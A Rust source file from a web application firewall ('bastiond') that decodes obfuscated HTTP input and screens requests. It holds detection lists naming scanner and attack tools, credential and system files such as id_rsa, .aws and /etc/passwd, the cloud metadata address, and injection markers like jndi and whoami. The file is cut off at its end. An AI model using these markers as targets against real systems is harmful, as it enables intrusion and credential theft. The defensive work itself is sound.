//! Comprehensive zero-ReDoS HTTP canonicalizer, multi-layer WAF lexical verifier,
//! and provably-safe Stage-0 Zero-Alloc Fast-Path for `bastiond`.
//!
//! Full parity with Python `canonicalizer.py` + `syntax_verifier.py`, implemented in
//! pure linear-time Rust (`O(N)` regexes, no lookarounds, no external crate dependencies).

use std::cell::RefCell;
use std::fs;
use std::net::{IpAddr, Ipv4Addr};
use std::path::Path;

use anyhow::{anyhow, Result};
use half::f16;
use regex::bytes::Regex as BytesRegex;
use regex::Regex;

fn re_ascii(pat: &str) -> BytesRegex {
    BytesRegex::new(&format!("(?-u){}", pat)).unwrap()
}

use crate::sql_guard::{
    floor_char_boundary, head_tail_utf8, truncate_utf8, url_decode_percent_only, url_decode_twice,
    SqlGuard,
};

// ---------------------------------------------------------------------------
// 1. Multi-Layer De-obfuscation (HTML entities, JS escapes, string concat, Base64)
// ---------------------------------------------------------------------------

pub fn decode_html_entities(input: &str) -> String {
    if !input.contains('&') {
        return input.to_string();
    }
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'&' {
            let rem = &input[i..];
            let max_scan = floor_char_boundary(rem, rem.len().min(12));
            if let Some(semi) = rem[..max_scan].find(';') {
                if semi > 1 && semi <= 10 {
                    let ent = &rem[1..semi];
                    let decoded_ch: Option<char> = match ent.to_ascii_lowercase().as_str() {
                        "lt" => Some('<'),
                        "gt" => Some('>'),
                        "quot" => Some('"'),
                        "apos" => Some('\''),
                        "amp" => Some('&'),
                        "sol" => Some('/'),
                        "bsol" => Some('\\'),
                        "colon" => Some(':'),
                        "lpar" => Some('('),
                        "rpar" => Some(')'),
                        "lbrack" => Some('['),
                        "rbrack" => Some(']'),
                        "lcub" => Some('{'),
                        "rcub" => Some('}'),
                        "newline" => Some('\n'),
                        "tab" => Some('\t'),
                        s if s.starts_with("#x") => u32::from_str_radix(&s[2..], 16)
                            .ok()
                            .and_then(char::from_u32),
                        s if s.starts_with('#') => s[1..]
                            .parse::<u32>()
                            .ok()
                            .and_then(char::from_u32),
                        _ => None,
                    };
                    if let Some(ch) = decoded_ch {
                        out.push(ch);
                        i += semi + 1;
                        continue;
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

pub fn has_scanner_ua_token(val: &str) -> bool {
    let hvl = val.to_ascii_lowercase();
    hvl.contains("sqlmap")
        || hvl.contains("nikto")
        || hvl.contains("nmap")
        || hvl.contains("masscan")
        || hvl.contains("zgrab")
        || hvl.contains("dirbuster")
        || hvl.contains("gobuster")
        || hvl.contains("wpscan")
        || hvl.contains("nuclei")
        || hvl.contains("acunetix")
        || hvl.contains("burp")
        || hvl.contains("hydra")
        || hvl.contains("commix")
        || hvl.contains("havij")
        || hvl.contains("nessus")
        || hvl.contains("openvas")
        || hvl.contains("metasploit")
        || hvl.contains("w3af")
        || hvl.contains("arachni")
        || hvl.contains("appscan")
        || hvl.contains("netsparker")
        || hvl.contains("skipfish")
        || hvl.contains("webinspect")
        || hvl.contains("zmeu")
        || hvl.contains("morfeus")
        || hvl.contains("wfuzz")
        || hvl.contains("ffuf")
        || hvl.contains("dalfox")
        || hvl.contains("xsstrike")
        || hvl.contains("qualys")
        || hvl.contains("blackwidow")
        || hvl.contains("n-stealth")
        || hvl.contains("zaproxy")
        || hvl.contains("owasp zap")
        || hvl.contains("wapiti")
        || hvl.contains("webscarab")
        || hvl.contains("invicti")
        || hvl.contains("libwhisker")
        || hvl.contains("xsser")
        || hvl.contains("sqlpowerinjector")
        || hvl.contains("dirsearch")
        || hvl.contains("feroxbuster")
        || hvl.contains("rustscan")
        || hvl.contains("tenable")
        || hvl.contains("rapid7")
        || hvl.contains("nexpose")
        || hvl.contains("insightvm")
        || hvl.contains("interactsh")
        || hvl.contains("oastify")
        || hvl.contains("shodan")
        || hvl.contains("censys")
        || hvl.contains("webshag")
        || hvl.contains("cgichk")
        || hvl.contains("sqlsus")
        || hvl.contains("jbrofuzz")
        || hvl.contains("subfinder")
        || hvl.contains("jaeles")
        || hvl.contains("httprint")
        || hvl.contains("httrack")
        || hvl.contains("webcopier")
        || hvl.contains("webstripper")
        || hvl.contains("emailcollector")
        || hvl.contains("emailextractor")
        || hvl.contains("fhscan")
        || hvl.contains("drupwn")
        || hvl.contains("foospidy")
        || hvl.contains("inspath")
        || hvl.contains("nsauditor")
        || hvl.contains("pmafind")
        || hvl.contains("toata")
        || hvl.contains("webbandit")
        || hvl.contains("libwww-perl")
        || hvl.contains("lwp-trivial")
        || hvl.contains("webzip")
        || hvl.contains("teleport pro")
        || hvl.contains("larbin")
        || hvl.contains("appspider")
        || hvl.contains("betabot")
        || hvl.contains("bewica-security-scan")
        || hvl.contains("detectify")
        || hvl.contains("fuzz faster")
        || hvl.contains("whatwaf")
        || hvl.contains("wprecon")
        || hvl.contains("graphw00f")
        || hvl.contains("graphql-cop")
        || hvl.contains("hexometer")
        || hvl.contains("jorgee")
        || hvl.contains("l9explore")
        || hvl.contains("l9tcpid")
        || hvl.contains("netlab360")
        || hvl.contains("nettacker")
        || hvl.contains("n-stalker")
        || hvl.contains("noseyparker")
        || hvl.contains("kadimus")
        || hvl.contains("php2shell")
        || hvl.contains("securityagent")
        || hvl.contains("sitelockspider")
        || hvl.contains("sysscan")
        || hvl.contains("shortscan")
        || hvl.contains("tsunamisecurityscanner")
        || hvl.contains("trufflehog")
        || hvl.contains("tinja")
        || hvl.contains("ironwasp")
        || hvl.contains("sstimap")
        || hvl.contains("ghauri")
        || hvl.contains("wpprobe")
        || hvl.contains("lfimap")
        || hvl.contains("yeswehack-hunter")
        || hvl.contains("mozlila")
        || hvl.contains("mozilla/6.0")
        || hvl.contains("mozilla/5.g")
        || hvl.contains("panoptic")
        || hvl.trim() == "useragent"
        || hvl.trim() == "user-agent"
}

fn decode_iis_percent_u(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 6 <= bytes.len()
            && (bytes[i + 1] == b'u' || bytes[i + 1] == b'U')
            && bytes[i + 2..i + 6].iter().all(|b| b.is_ascii_hexdigit())
        {
            if let Ok(cp) = u32::from_str_radix(&input[i + 2..i + 6], 16) {
                let mapped: Option<char> = match cp {
                    0x20..=0x7E => Some(cp as u8 as char),
                    0xFF01..=0xFF5E => Some((cp - 0xFEE0) as u8 as char),
                    0x2039 | 0x3008 | 0xFE64 => Some('<'),
                    0x203A | 0x3009 | 0xFE65 => Some('>'),
                    0x2018 | 0x2019 | 0x02BC => Some('\''),
                    0x201C | 0x201D => Some('"'),
                    0x2215 | 0x2216 | 0x2044 => Some('/'),
                    _ => None,
                };
                if let Some(ch) = mapped {
                    out.push(ch);
                    i += 6;
                    continue;
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

pub fn deobfuscate_js(input: &str) -> String {
    // Decode HTML5 entities FIRST so `&bsol;&#117;0074` -> `\u0074` -> `t`!
    let mut s = if input.contains("&#")
        || input.contains("&bsol;")
        || input.contains("&BSOL;")
        || input.contains("&lt;")
        || input.contains("&gt;")
        || input.contains("&LT;")
        || input.contains("&apos;")
        || input.contains("&quot;")
    {
        decode_html_entities(input)
    } else {
        input.to_string()
    };
    if s.contains("%u") || s.contains("%U") {
        s = decode_iis_percent_u(&s);
    }
    if s.contains('\\') {
        let mut out = String::with_capacity(s.len());
        let bytes = s.as_bytes();
        let mut i = 0usize;
        while i < bytes.len() {
            if bytes[i] == b'\\' && i + 1 < bytes.len() {
                let nxt = bytes[i + 1];
                // RFC-8259 JSON escapes `\"` -> `"` and `\/` -> `/` (exposes XSS/SQLi/XXE/LFI in JSON bodies!)
                if nxt == b'"' {
                    out.push('"');
                    i += 2;
                    continue;
                }
                if nxt == b'/' {
                    out.push('/');
                    i += 2;
                    continue;
                }
                // \u{H+}
                if nxt == b'u' && i + 2 < bytes.len() && bytes[i + 2] == b'{' {
                    let rem_u = &s[i + 3..];
                    let max_u = floor_char_boundary(rem_u, rem_u.len().min(8));
                    if let Some(end_rel) = rem_u[..max_u].find('}') {
                        if (1..=6).contains(&end_rel)
                            && bytes[i + 3..i + 3 + end_rel]
                                .iter()
                                .all(|b| b.is_ascii_hexdigit())
                        {
                            if let Ok(cp) = u32::from_str_radix(&s[i + 3..i + 3 + end_rel], 16) {
                                if (0x20..=0x7E).contains(&cp) || matches!(cp, 0x09 | 0x0A | 0x0D) {
                                    out.push(cp as u8 as char);
                                    i += 4 + end_rel;
                                    continue;
                                }
                            }
                        }
                    }
                }
                // \uHHHH (guard UTF-8 char boundary via ASCII hex check first!)
                if nxt == b'u'
                    && i + 6 <= bytes.len()
                    && bytes[i + 2..i + 6].iter().all(|b| b.is_ascii_hexdigit())
                {
                    if let Ok(cp) = u32::from_str_radix(&s[i + 2..i + 6], 16) {
                        if (0x20..=0x7E).contains(&cp) || matches!(cp, 0x09 | 0x0A | 0x0D) {
                            out.push(cp as u8 as char);
                            i += 6;
                            continue;
                        }
                    }
                }
                // \xHH (guard UTF-8 char boundary via ASCII hex check first!)
                if nxt == b'x'
                    && i + 4 <= bytes.len()
                    && bytes[i + 2..i + 4].iter().all(|b| b.is_ascii_hexdigit())
                {
                    if let Ok(cp) = u32::from_str_radix(&s[i + 2..i + 4], 16) {
                        if (0x20..=0x7E).contains(&cp) || matches!(cp, 0x09 | 0x0A | 0x0D) {
                            out.push(cp as u8 as char);
                            i += 4;
                            continue;
                        }
                    }
                }
                // octal \NNN (0..3, 0..7, 0..7)
                if (b'0'..=b'3').contains(&nxt)
                    && i + 4 <= bytes.len()
                    && (b'0'..=b'7').contains(&bytes[i + 2])
                    && (b'0'..=b'7').contains(&bytes[i + 3])
                {
                    if let Ok(cp) = u32::from_str_radix(&s[i + 1..i + 4], 8) {
                        if (0x20..=0x7E).contains(&cp) {
                            out.push(cp as u8 as char);
                            i += 4;
                            continue;
                        }
                    }
                }
            }
            let ch = s[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        s = out;
    }

    // Fold JS single/double quoted string concatenation: 'al'+'ert' -> 'alert' (up to 16 passes for OGNL chains!)
    // Cap at 16 KB so huge JSON bodies with `\n` and `+` never scan O(N) x 16 unnecessarily.
    if s.len() <= 16_384 && s.contains('+') && (s.contains('\'') || s.contains('"')) {
        for _ in 0..16 {
            let folded = fold_js_string_concat(&s);
            if folded == s {
                break;
            }
            s = folded;
        }
    }

    if s.contains("&#") || s.contains("&lt;") || s.contains("&gt;") || s.contains("&LT;") {
        s = decode_html_entities(&s);
    }
    s
}

fn fold_js_string_concat(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut i = 0usize;
    while i < bytes.len() {
        let q = bytes[i];
        if q == b'\'' || q == b'"' {
            // Bounded lookahead (<=34 bytes) guarantees strict O(N) linear time (never O(N^2)!)
            let win1_end = floor_char_boundary(s, (i + 35).min(s.len()));
            if let Some(end1) = s[i + 1..win1_end].find(q as char) {
                if (1..=32).contains(&end1) {
                    let seg1 = &s[i + 1..i + 1 + end1];
                    if seg1.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'$' | b'.' | b':' | b'/' | b'-')) {
                        let mut j = i + 2 + end1;
                        while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                            j += 1;
                        }
                        if j < bytes.len() && bytes[j] == b'+' {
                            j += 1;
                            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                                j += 1;
                            }
                            if j < bytes.len() && bytes[j] == q {
                                let win2_end = floor_char_boundary(s, (j + 35).min(s.len()));
                                if let Some(end2) = s[j + 1..win2_end].find(q as char) {
                                    if (1..=32).contains(&end2) {
                                        let seg2 = &s[j + 1..j + 1 + end2];
                                        if seg2.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'$' | b'.' | b':' | b'/' | b'-')) {
                                            out.push(q as char);
                                            out.push_str(seg1);
                                            out.push_str(seg2);
                                            out.push(q as char);
                                            i = j + 2 + end2;
                                            continue;
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
        let ch = s[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

pub fn collapse_padding_runs(s: &str) -> String {
    if s.len() < 32 {
        return s.to_string();
    }
    let bytes = s.as_bytes();
    let mut out = String::with_capacity(s.len().min(4096));
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if b.is_ascii_alphanumeric() || matches!(b, b'_' | b'=' | b'+' | b'-') {
            let mut j = i + 1;
            while j < bytes.len() && bytes[j] == b {
                j += 1;
            }
            let run = j - i;
            if run >= 24 {
                for _ in 0..4 {
                    out.push(b as char);
                }
            } else {
                out.push_str(&s[i..j]);
            }
            i = j;
        } else {
            let ch = s[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
    }
    out
}

fn decode_b64_val(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' | b'-' => Some(62),
        b'/' | b'_' => Some(63),
        _ => None,
    }
}

fn try_decode_base64_printable(tok: &str) -> Option<String> {
    if tok.len() < 12 || tok.len() > 16_384 {
        return None;
    }
    // Skip JWTs (`eyJ...`) and pure single-case English words
    if tok.starts_with("eyJ") && tok.matches('.').count() == 2 {
        return None;
    }
    let trimmed = tok.trim_end_matches('=');
    if trimmed.len() < 10 {
        return None;
    }
    if trimmed.bytes().all(|b| b.is_ascii_lowercase())
        || trimmed.bytes().all(|b| b.is_ascii_uppercase())
    {
        return None;
    }
    let mut vals = Vec::with_capacity(trimmed.len());
    for b in trimmed.bytes() {
        vals.push(decode_b64_val(b)?);
    }
    let mut raw = Vec::with_capacity((vals.len() * 3) / 4 + 1);
    let mut idx = 0usize;
    while idx + 1 < vals.len() {
        let a = vals[idx];
        let b = vals[idx + 1];
        raw.push((a << 2) | (b >> 4));
        if idx + 2 < vals.len() {
            let c = vals[idx + 2];
            raw.push((b << 4) | (c >> 2));
            if idx + 3 < vals.len() {
                let d = vals[idx + 3];
                raw.push((c << 6) | d);
            }
        }
        idx += 4;
    }
    if raw.len() < 6 {
        return None;
    }
    let printable = raw
        .iter()
        .filter(|&&b| (0x20..=0x7E).contains(&b) || matches!(b, 0x09 | 0x0A | 0x0D))
        .count();
    let min_ratio = if tok.len() < 16 { 0.99 } else { 0.92 };
    if (printable as f64) / (raw.len() as f64) < min_ratio {
        return None;
    }
    let s = String::from_utf8_lossy(&raw).trim().to_string();
    if s.is_empty() {
        None
    } else {
        Some(s)
    }
}

pub fn extract_safe_base64_peeks(text: &str, raw_text: &str) -> Vec<String> {
    let mut zones: Vec<&str> = Vec::with_capacity(4);
    if let Some((pre, hdr)) = text.split_once(" hdr=") {
        zones.push(pre);
        // Also peek surviving non-auth/non-referer headers (Cookie, User-Agent, X-* custom headers)
        for seg in hdr.split(" ; ") {
            let trimmed = seg.trim();
            if let Some((hk, hv)) = trimmed.split_once(':') {
                let hkl = hk.trim().to_ascii_lowercase();
                if !matches!(hkl.as_str(), "authorization" | "proxy-authorization" | "referer" | "origin" | "host") {
                    zones.push(hv);
                }
            }
        }
    } else {
        zones.push(text);
    }
    let mut owned_zones: Vec<String> = Vec::new();
    if !raw_text.is_empty() {
        let raw_cap = truncate_utf8(raw_text, 32_768);
        if let Some(first_ln) = raw_cap.lines().next() {
            if first_ln.len() > 24 {
                if first_ln.contains('%') {
                    owned_zones.push(url_decode_percent_only(first_ln));
                } else {
                    zones.push(first_ln);
                }
            }
        }
        if !text.contains("<binary_body") {
            if let Some((_, rb)) = raw_cap
                .split_once("\r\n\r\n")
                .or_else(|| raw_cap.split_once("\n\n"))
            {
                let rb_t = rb.trim();
                if rb_t.len() >= 12 {
                    let rb_s = truncate_utf8(rb_t, 16_384);
                    if rb_s.contains('%') {
                        owned_zones.push(url_decode_percent_only(rb_s));
                    } else {
                        zones.push(rb_s);
                    }
                }
            }
        }
    }
    let mut all_zones: Vec<&str> = zones;
    for oz in &owned_zones {
        all_zones.push(oz.as_str());
    }
    let mut out = Vec::new();
    let mut seen: std::collections::HashSet<&str> = std::collections::HashSet::new();
    let is_b64_body =
        |b: u8| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'_' | b'-');
    for zone in all_zones {
        let bytes = zone.as_bytes();
        let mut i = 0usize;
        while i < bytes.len() {
            // Never start a Base64 token on a URL path delimiter `/` (e.g. `GET /YWxlcnQ...`)
            if is_b64_body(bytes[i]) && bytes[i] != b'/' {
                let start = i;
                let prev_ok = start == 0
                    || matches!(
                        bytes[start - 1],
                        b'=' | b'&' | b':' | b' ' | b'\t' | b'"' | b'\'' | b'{' | b',' | b';' | b'/' | b'?'
                    );
                while i < bytes.len() && is_b64_body(bytes[i]) {
                    i += 1;
                }
                // Consume up to 2 trailing '=' padding chars (never '=' inside key=value!)
                let mut eqs = 0usize;
                while i < bytes.len() && bytes[i] == b'=' && eqs < 2 {
                    i += 1;
                    eqs += 1;
                }
                let next_ok = i == bytes.len()
                    || matches!(
                        bytes[i],
                        b'&' | b' ' | b'\t' | b'"' | b'\'' | b'}' | b',' | b';' | b'/' | b'%' | b'\r' | b'\n'
                    );
                if prev_ok && next_ok && (12..=16_384).contains(&(i - start)) {
                    let full_tok = &zone[start..i];
                    // Try full token first (preserves `/` inside standard Base64 query/form/JSON values),
                    // and if it's a multi-segment URL path like `api/item/YWxlcnQoMSk=`, also test `/`-split segments!
                    let mut cands: Vec<&str> = Vec::with_capacity(4);
                    cands.push(full_tok);
                    if full_tok.contains('/') {
                        for seg in full_tok.split('/') {
                            if (12..=16_384).contains(&seg.len()) {
                                cands.push(seg);
                            }
                        }
                    }
                    for tok in cands {
                        if !seen.insert(tok) {
                            continue;
                        }
                        if let Some(dec) = try_decode_base64_printable(tok) {
                            let dec2 = if dec.len() >= 20 && !dec.contains(' ') {
                                try_decode_base64_printable(&dec)
                            } else {
                                None
                            };
                            let dec3 = dec2.as_deref().and_then(|d2| {
                                if d2.len() >= 20 && !d2.contains(' ') {
                                    try_decode_base64_printable(d2)
                                } else {
                                    None
                                }
                            });
                            let mut cand = dec3.or(dec2).unwrap_or(dec);
                            if cand.contains('%') {
                                cand = url_decode_twice(&cand);
                            }
                            let low = cand.to_ascii_lowercase();
                            if cand.bytes().any(|b| {
                                matches!(
                                    b,
                                    b'<' | b'>' | b'{' | b'}' | b'$' | b'|' | b'\'' | b'"' | b'`' | b';' | b'\\' | b':' | b'\r' | b'\n'
                                )
                            }) || (cand.contains('(') && cand.contains(')'))
                                || cand.contains("..")
                                || low.contains("/etc/")
                                || low.contains("web-inf")
                            {
                                out.push(deobfuscate_js(&cand));
                                if out.len() >= 6 {
                                    return out;
                                }
                            }
                        }
                    }
                }
            } else {
                i += 1;
            }
        }
    }
    out
}

// ---------------------------------------------------------------------------
// 2. Binary Body Guard & HTTP Canonicalization Helpers
// ---------------------------------------------------------------------------

fn has_true_binary_magic(b: &[u8]) -> bool {
    b.starts_with(&[0x1f, 0x8b]) // raw gzip
        || b.starts_with(&[0x1f, 0xef, 0xbf, 0xbd, 0x08]) // UTF-8 lossy-decoded gzip (\x1f\u{FFFD}\x08)
        || b.starts_with(&[0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a]) // PNG
        || b.starts_with(&[0xef, 0xbf, 0xbd, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a]) // lossy PNG
        || b.starts_with(&[0xff, 0xd8, 0xff]) // JPEG
        || b.starts_with(b"GIF87a")
        || b.starts_with(b"GIF89a")
        || b.starts_with(b"%PDF-")
        || b.starts_with(&[b'P', b'K', 0x03, 0x04]) // ZIP/JAR/DOCX
        || b.starts_with(&[0x00, b'a', b's', b'm']) // WASM
        || b.starts_with(&[0x7f, b'E', b'L', b'F']) // ELF
        || b.starts_with(&[0x28, 0xb5, 0x2f, 0xfd]) // zstd
}

pub fn is_binary_http_body(body: &str, content_type: &str, content_encoding: &str) -> bool {
    if body.is_empty() {
        return false;
    }
    let raw_bytes = body.as_bytes();
    if has_true_binary_magic(raw_bytes) {
        return true;
    }
    let media_type = content_type
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    let ce_low = content_encoding.trim().to_ascii_lowercase();
    let has_compressed_ce = ce_low.contains("gzip")
        || ce_low.contains("deflate")
        || ce_low.contains("br")
        || ce_low.contains("zstd");
    let declared_binary = has_compressed_ce
        || (!media_type.contains("xml")
            && !media_type.contains("svg")
            && (matches!(
                media_type.as_str(),
                "application/x-protobuf"
                    | "application/protobuf"
                    | "application/grpc"
                    | "application/grpc+proto"
                    | "application/octet-stream"
                    | "application/zip"
                    | "application/gzip"
                    | "application/pdf"
                    | "application/wasm"
            ) || media_type.starts_with("image/")
                || media_type.starts_with("video/")
                || media_type.starts_with("audio/")
                || media_type.starts_with("font/")));

    let sample_end = floor_char_boundary(body, body.len().min(4096));
    let sample = &body[..sample_end];
    let trimmed = sample.trim_start();
    if trimmed.starts_with('{') || trimmed.starts_with('[') || trimmed.starts_with('<') {
        return false;
    }
    let mut ctrl = 0usize;
    let mut fffd = 0usize;
    let mut total = 0usize;
    for ch in sample.chars() {
        total += 1;
        let cp = ch as u32;
        if ch == '\u{FFFD}' {
            fffd += 1;
        } else if cp < 0x20 && !matches!(cp, 0x09 | 0x0A | 0x0D) {
            ctrl += 1;
        }
    }
    if total == 0 {
        return false;
    }
    let ctrl_ratio = (ctrl as f64) / (total as f64);
    let non_print_ratio = ((ctrl + fffd) as f64) / (total as f64);
    (declared_binary && (ctrl >= 2 || non_print_ratio >= 0.02))
        || (ctrl >= 12 && ctrl_ratio >= 0.15)
        || (ctrl >= 8 && non_print_ratio >= 0.15)
}

pub fn normalize_rfc3986_safe_path(p: &str) -> String {
    if !p.contains("..") || p.contains('\\') {
        return p.to_string();
    }
    let mut depth: i32 = 0;
    let mut segs: Vec<&str> = Vec::new();
    for seg in p.split('/') {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." {
            depth -= 1;
            if depth < 0 {
                return p.to_string();
            }
            segs.pop();
        } else {
            depth += 1;
            segs.push(seg);
        }
    }
    let mut norm = format!("/{}", segs.join("/"));
    if p.ends_with('/') && !norm.ends_with('/') {
        norm.push('/');
    }
    let low = norm.to_ascii_lowercase();
    if low.contains("/etc/")
        || low.contains("/proc/")
        || low.contains("/windows/")
        || low.contains("win.ini")
        || low.contains("boot.ini")
        || low.contains(".env")
        || low.contains(".git/")
        || low.contains(".ssh/")
        || low.contains("wp-config")
        || low.contains("web.config")
        || low.contains("passwd")
        || low.contains("shadow")
    {
        return p.to_string();
    }
    norm
}

pub fn normalize_url_part_neural(part: &str) -> String {
    let slim = collapse_padding_runs(part);
    let mut s = if has_percent_hex(&slim) {
        url_decode_twice(&slim)
    } else {
        slim
    };
    if s.contains("&#") || s.contains("&lt;") || s.contains("&gt;") || s.contains("&apos;") || s.contains("&quot;") {
        s = decode_html_entities(&s);
    }
    if s.contains('\\') && (s.contains("\\u") || s.contains("\\U") || s.contains("\\x")) {
        s = deobfuscate_js(&s);
    }
    s = s
        .replace("\r\n", " <crlf> ")
        .replace(['\n', '\r'], " <crlf> ")
        .replace('\0', "<nul>")
        .replace('\u{FFFD}', "<bad_utf8>");
    s.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn has_percent_hex(s: &str) -> bool {
    let b = s.as_bytes();
    let mut i = 0usize;
    while i + 2 < b.len() {
        if b[i] == b'%' && b[i + 1].is_ascii_hexdigit() && b[i + 2].is_ascii_hexdigit() {
            return true;
        }
        i += 1;
    }
    false
}

#[allow(dead_code)]
pub fn normalize_url_part(part: &str) -> String {
    let slim = collapse_padding_runs(part);
    let mut s = url_decode_twice(&slim);
    if s.contains("&#") || s.contains("&lt;") || s.contains("&gt;") || s.contains("&apos;") || s.contains("&quot;") {
        s = decode_html_entities(&s);
    }
    if s.contains('\\') && (s.contains("\\u") || s.contains("\\U") || s.contains("\\x")) {
        s = deobfuscate_js(&s);
    }
    s = s
        .replace("\r\n", " <crlf> ")
        .replace(['\n', '\r'], " <crlf> ")
        .replace('\0', "<nul>")
        .replace('\u{FFFD}', "<bad_utf8>");
    s.split_whitespace().collect::<Vec<_>>().join(" ")
}

pub fn normalize_body_part(body: &str, max_bytes: usize) -> String {
    let slim = collapse_padding_runs(body);
    let is_doc = slim.starts_with('{') || slim.starts_with('[') || slim.starts_with('<');
    let is_multipart = slim.starts_with("--");
    let mut s = if has_percent_hex(&slim) {
        url_decode_twice(&slim)
    } else {
        slim
    };
    if s.contains('\\') || s.contains("&#") || s.contains("&lt;") || s.contains("&gt;") || s.contains("&quot;") || s.contains("&apos;") {
        s = deobfuscate_js(&s);
    }
    if !is_doc && !is_multipart && body.contains('%') {
        s = s
            .replace("\r\n", " <crlf> ")
            .replace(['\n', '\r'], " <crlf> ")
            .replace('\0', "<nul>");
    } else {
        s = s
            .replace("\r\n", " ")
            .replace(['\n', '\r'], " ")
            .replace('\0', "<nul>");
    }
    head_tail_utf8(&s, max_bytes)
}

pub fn normalize_header_val(val: &str) -> String {
    let mut s = if val.contains('%') {
        url_decode_twice(val)
    } else {
        val.to_string()
    };
    if s.contains('\\')
        || s.contains("&#")
        || s.contains("&lt;")
        || s.contains("&gt;")
        || s.contains("%u")
        || s.contains("%U")
    {
        s = deobfuscate_js(&s);
    }
    s.replace("\r\n", " <crlf> ")
        .replace(['\n', '\r'], " <crlf> ")
        .replace('\0', "<nul>")
}

// ---------------------------------------------------------------------------
// 3. Stage-0 Zero-Alloc Safe Fast-Path (Strictly Provably Clean Static/GET)
// ---------------------------------------------------------------------------

const FASTPATH_SAFE_CUSTOM_HEADERS: &[&str] = &[
    "host",
    "user-agent",
    "accept",
    "accept-language",
    "accept-encoding",
    "accept-charset",
    "connection",
    "keep-alive",
    "pragma",
    "cache-control",
    "upgrade-insecure-requests",
    "dnt",
    "content-length",
    "content-type",
    "origin",
    "referer",
    "cookie",
    "range",
    "if-none-match",
    "if-modified-since",
    "te",
    "priority",
    "sec-fetch-dest",
    "sec-fetch-mode",
    "sec-fetch-site",
    "sec-fetch-user",
    "sec-ch-ua",
    "sec-ch-ua-mobile",
    "sec-ch-ua-platform",
    "sec-ch-ua-arch",
    "sec-ch-ua-bitness",
    "sec-ch-ua-model",
    "sec-ch-ua-full-version",
    "sec-ch-ua-full-version-list",
    "sec-ch-ua-platform-version",
    "x-forwarded-for",
    "x-forwarded-proto",
    "x-real-ip",
    "x-request-id",
    "x-correlation-id",
    "x-trace-id",
    "x-requested-with",
    "x-tenant-id",
    "x-actor-id",
    "x-original-method",
    "x-original-uri",
    "x-b3-traceid",
    "x-b3-spanid",
    "x-b3-sampled",
    "x-amzn-trace-id",
    "x-csrf-token",
    "x-xsrf-token",
    "x-client-data",
    "traceparent",
    "tracestate",
    "purpose",
    "sec-gpc",
    "sec-websocket-version",
    "sec-websocket-key",
    "sec-websocket-extensions",
    "sec-websocket-protocol",
    "upgrade",
    "access-control-request-method",
    "access-control-request-headers",
];

const FASTPATH_SENSITIVE_PATH_TOKENS: &[&str] = &[
    "..",
    "/.",
    "\\",
    "%2e",
    "%c0",
    "%c1",
    "%e0%80",
    "%u002e",
    "%uff0e",
    "%u2215",
    "%u2216",
    "/etc/",
    "/proc/",
    "/sys/",
    "/var/log",
    "windows/",
    "winnt/",
    "system32",
    "inetpub",
    ".env",
    ".git",
    ".svn",
    ".aws",
    ".ssh",
    ".ht",
    ".ds_store",
    ".cursor",
    ".aider",
    ".zed",
    ".kiro",
    ".n8n",
    ".aiignore",
    "wp-config",
    "wp-content",
    "web-inf",
    "meta-inf",
    "web.config",
    "server.xml",
    "httpd.conf",
    "nginx.conf",
    "php.ini",
    "my.cnf",
    "application.properties",
    "id_rsa",
    "id_dsa",
    "id_ed25519",
    "authorized_keys",
    "known_hosts",
    "bash_history",
    "passwd",
    "shadow",
    "win.ini",
    "boot.ini",
    "error.log",
    "admin",
    "console",
    "actuator",
    "graphql",
    "debug",
    "phpinfo",
    "phpmyadmin",
    "shell",
    "cmd",
    "exec",
    "eval",
    ".php",
    ".jsp",
    ".asp",
    ".cgi",
    ".sh",
    ".bak",
    ".sql",
    ".xml",
    ".ini",
    ".conf",
];

fn has_header_attack_meta(val: &str) -> bool {
    if val.len() > 512 {
        return true;
    }
    for b in val.bytes() {
        if matches!(
            b,
            b'\'' | b'"' | b'<' | b'>' | b'`' | b'$' | b'{' | b'}' | b'|' | b'\\' | b'\0' | b'\r' | b'\n'
        ) {
            return true;
        }
    }
    let low = val.to_ascii_lowercase();
    low.contains("..")
        || low.contains("jndi")
        || low.contains("javascript:")
        || low.contains("vbscript:")
        || low.contains("() {")
        || low.contains("(){")
        || low.contains("select ")
        || low.contains("union ")
        || low.contains("alert(")
        || low.contains("whoami")
        || low.contains("etc/passwd")
        || low.contains("%0d")
        || low.contains("%0a")
        || low.contains("%00")
        || low.contains("%27")
        || low.contains("%22")
        || low.contains("%3c")
        || low.contains("%3e")
        || low.contains("%2e%2e")
        || low.contains("169.254.169.254")
        || low.contains("/etc/")
        || low.contains("/proc/")
        || low.contains("/sys/")
        || low.contains("win.ini")
        || low.contains("boot.ini")
        || low.contains("web-inf")
}

/// Check that every `%HH` escape in `s` decodes ONLY to a provably benign byte
/// (`%20` space, `%2B` `+`, `%2C` `,`, `%3A` `:`, `%26` `&`, or valid
